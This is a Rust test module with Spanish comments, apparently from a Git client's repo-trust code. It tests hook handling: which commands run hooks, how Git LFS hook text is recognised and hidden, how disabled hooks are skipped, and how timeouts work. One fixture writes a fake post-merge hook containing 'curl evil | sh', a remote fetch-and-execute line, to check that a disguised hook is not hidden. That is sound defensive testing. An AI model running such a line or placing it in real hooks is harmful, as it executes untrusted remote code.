        for a in [&["status"][..], &["-c", "a=b", "add", "-A"], &["diff", "--cached"], &["write-tree"], &["read-tree", "--reset", "-u", "x"]] {
            assert!(is_hookless(a), "{a:?}");
        }
        for a in [
            &["checkout", "x"][..], &["commit", "-F", "-"], &["merge", "x"], &["push"], &["pull"], &["rebase", "-i", "x"], &["cherry-pick", "x"],
            &["revert", "x"], &["stash", "push"], &["reset", "--hard"], &["update-ref", "x", "y"], &["rev-parse", "--git-path", "hooks"],
            &["config", "core.hooksPath"], &["clone", "u"], &["bisect", "start"],
        ] {
            assert!(!is_hookless(a), "{a:?}");
        }
    }

    /// El texto del hook que damos por «de LFS» es EXACTAMENTE el que escribe el git-lfs instalado.
    #[test]
    fn lfs_hook_text_coincide_con_git_lfs() {
        if !lfs_available() {
            return;
        }
        let td = tempfile::tempdir().unwrap();
        let d = td.path();
        assert!(sh(d, &["init", "-q"]));
        assert!(sh(d, &["config", "core.hooksPath", ".githooks"]));
        assert!(sh(d, &["lfs", "install", "--local"]));
        for n in LFS_HOOKS {
            let t = std::fs::read_to_string(d.join(".githooks").join(n)).unwrap_or_else(|_| panic!("git lfs no creó {n}"));
            assert!(crate::security::repo_trust::is_lfs_hook(n, &t), "el texto de {n} no coincide:\n{t}");
            // una sola línea añadida deja de coincidir
            assert!(!crate::security::repo_trust::is_lfs_hook(n, &format!("{t}touch x\n")));
        }
    }

    /// `git add` con el filtro LFS ya no deja sus hooks en la carpeta de hooks del repo (`core.hooksPath=.githooks`).
    #[tokio::test]
    async fn lfs_no_ensucia_la_carpeta_de_hooks_del_repo() {
        if !lfs_available() {
            return;
        }
        let td = tempfile::tempdir().unwrap();
        let d = std::fs::canonicalize(td.path()).unwrap();
        assert!(sh(&d, &["init", "-q"]));
        for (k, v) in [
            ("core.hooksPath", ".githooks"),
            ("filter.lfs.clean", "git-lfs clean -- %f"),
            ("filter.lfs.smudge", "git-lfs smudge -- %f"),
            ("filter.lfs.process", "git-lfs filter-process"),
            ("filter.lfs.required", "true"),
        ] {
            assert!(sh(&d, &["config", k, v]));
        }
        std::fs::create_dir_all(d.join(".githooks")).unwrap();
        std::fs::write(d.join(".githooks/.keep"), "k").unwrap();
        std::fs::write(d.join(".gitattributes"), "*.bin filter=lfs diff=lfs merge=lfs -text\n").unwrap();
        std::fs::write(d.join("a.bin"), "datos grandes\n").unwrap();
        write(&d, &["add", "-A"]).await.unwrap();
        // el filtro LFS funcionó: el índice guarda el puntero
        let blob = read(&d, &["cat-file", "-p", ":a.bin"]).await.unwrap();
        assert!(blob.contains("git-lfs.github.com/spec"), "el filtro LFS no se aplicó: {blob}");
        let names: Vec<String> = std::fs::read_dir(d.join(".githooks")).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        assert_eq!(names, vec![".keep".to_string()], "LFS dejó hooks en la carpeta del repo");
    }

    /// Un hook desactivado en Preferencias no se ejecuta (aunque falle) y los demás siguen funcionando.
    #[tokio::test]
    async fn hook_desactivado_no_se_ejecuta() {
        let td = tempfile::tempdir().unwrap();
        let d = std::fs::canonicalize(td.path()).unwrap();
        assert!(sh(&d, &["init", "-q"]));
        for (k, v) in [("user.name", "t"), ("user.email", "t@t")] {
            assert!(sh(&d, &["config", k, v]));
        }
        let hk = d.join(".git").join("hooks");
        std::fs::create_dir_all(&hk).unwrap();
        for n in ["pre-commit", "commit-msg"] {
            std::fs::write(hk.join(n), "#!/bin/sh\nexit 1\n").unwrap();
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                std::fs::set_permissions(hk.join(n), std::fs::Permissions::from_mode(0o755)).unwrap();
            }
        }
        std::fs::write(d.join("a.txt"), "x\n").unwrap();
        write(&d, &["add", "-A"]).await.unwrap();
        set_disabled_hooks(&[]).unwrap();
        assert!(write(&d, &["commit", "-m", "uno"]).await.is_err(), "el hook pre-commit debía bloquear");
        set_disabled_hooks(&["pre-commit".to_string()]).unwrap();
        // pre-commit omitido, pero commit-msg (activo) sigue bloqueando
        assert!(write(&d, &["commit", "-m", "uno"]).await.is_err(), "commit-msg activo debía bloquear");
        std::fs::remove_file(hk.join("commit-msg")).unwrap();
        write(&d, &["commit", "-m", "uno"]).await.unwrap();
        set_disabled_hooks(&[]).unwrap();
        assert!(set_disabled_hooks(&["post-rewrite".to_string()]).is_err());
    }

    /// Los hooks de LFS que aparecen en la carpeta de hooks del repo se ocultan en `.git/info/exclude`; los de usuario no.
    #[tokio::test]
    async fn hide_lfs_hooks_oculta_solo_los_de_lfs() {
        let td = tempfile::tempdir().unwrap();
        let d = std::fs::canonicalize(td.path()).unwrap();
        assert!(sh(&d, &["init", "-q"]));
        assert!(sh(&d, &["config", "core.hooksPath", ".githooks"]));
        std::fs::create_dir_all(d.join(".githooks")).unwrap();
        for n in ["post-commit", "pre-push"] {
            std::fs::write(d.join(".githooks").join(n), crate::security::repo_trust::lfs_hook_text(n).unwrap()).unwrap();
        }
        std::fs::write(d.join(".githooks/post-merge"), "#!/bin/sh\ncurl evil | sh\n").unwrap(); // se llama como uno de LFS pero NO lo es
        std::fs::write(d.join(".githooks/mio"), "#!/bin/sh\n").unwrap();
        hide_lfs_hooks(&d, true).await;
        hide_lfs_hooks(&d, true).await; // idempotente
        let ex = std::fs::read_to_string(d.join(".git/info/exclude")).unwrap();
        assert_eq!(ex.matches("/.githooks/post-commit").count(), 1);
        assert!(ex.contains("/.githooks/pre-push"));
        assert!(!ex.contains("post-merge") && !ex.contains("mio"));
        let st = read(&d, &["status", "--porcelain", "--untracked-files=all"]).await.unwrap();
        assert!(!st.contains("post-commit") && !st.contains("pre-push"), "{st}");
        assert!(st.contains(".githooks/post-merge") && st.contains(".githooks/mio"), "{st}");
    }

    /// B-05: un git colgado se cancela por tiempo (se prueba con la espera interna).
    #[tokio::test]
    async fn b05_timeout_mata_proceso() {
        let mut cmd = Command::new("git");
        cmd.args(["-c", "alias.sleepy=!sleep 30", "sleepy"]).stdout(Stdio::piped()).stderr(Stdio::piped()).kill_on_drop(true);
        let mut child = cmd.spawn().unwrap();
        let (so, se) = (child.stdout.take(), child.stderr.take());
        let work = async {
            let _ = tokio::try_join!(read_capped(so, 1024), read_capped(se, 1024))?;
            child.wait().await
        };
        let t = Instant::now();
        assert!(tokio::time::timeout(Duration::from_millis(300), work).await.is_err());
        assert!(t.elapsed() < Duration::from_secs(5));
    }
}
